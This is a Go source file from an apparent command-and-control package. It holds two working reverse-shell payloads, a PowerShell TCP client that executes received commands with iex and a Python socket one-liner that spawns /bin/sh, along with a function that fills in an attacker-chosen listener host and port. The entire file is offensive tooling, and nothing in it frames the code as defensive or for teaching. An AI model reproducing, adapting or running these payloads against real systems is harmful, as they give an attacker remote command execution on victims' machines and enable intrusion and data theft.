package c2

import "fmt"

// Generator constants: a PowerShell TCP reverse shell and a Python socket
// one-liner, rendered for a listener the operator names.
const psLoop = `$c=New-Object System.Net.Sockets.TcpClient('%s',%d);$s=$c.GetStream();[byte[]]$b=0..65535|%%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$o=(iex $d 2>&1|Out-String);$o2=$o+'PS '+(pwd).Path+'> ';$by=([text.encoding]::ASCII).GetBytes($o2);$s.Write($by,0,$by.Length);$s.Flush()};$c.Close()`

const pyLoop = `import socket,os,pty;s=socket.socket();s.connect(("%s",%d));[os.dup2(s.fileno(),x) for x in (0,1,2)];pty.spawn("/bin/sh")`

func render(host string, port int) string {
	return fmt.Sprintf(psLoop, host, port) + fmt.Sprintf(pyLoop, host, port)
}
